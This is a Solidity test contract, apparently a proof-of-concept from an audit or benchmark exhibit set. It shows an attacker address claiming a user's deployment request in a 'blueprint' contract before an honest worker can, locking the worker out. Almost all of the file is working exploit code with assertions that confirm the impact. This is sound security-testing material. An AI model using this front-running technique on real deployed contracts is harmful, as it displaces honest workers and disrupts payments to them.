// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L10_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);
    address internal constant WORKER = address(0xCAFE);
    address internal constant USER = address(0xABCD);

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(address user, bytes32 pid, string memory proposal)
        internal
        returns (bytes32 reqId)
    {
        vm.prank(user);
        reqId = blueprint.createAgentWithToken(pid, proposal, address(0), "https://server", address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(USER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setupPayment();

        // Before probe: honest worker claims request A
        bytes32 pidA = keccak256("projA");
        bytes32 reqA = _createRequest(USER, pidA, "proposalA");
        vm.prank(WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pidA, reqA))
        );

        // Attack: attacker claims request B before the honest worker
        bytes32 pidB = keccak256("projB");
        bytes32 reqB = _createRequest(USER, pidB, "proposalB");
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // After probe: honest worker can no longer claim fresh request B
        vm.prank(WORKER);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pidB, reqB))
        );

        assertTrue(okBefore, "before probe should succeed");
        assertFalse(okAfter, "attacker displaced honest worker");
    }
}
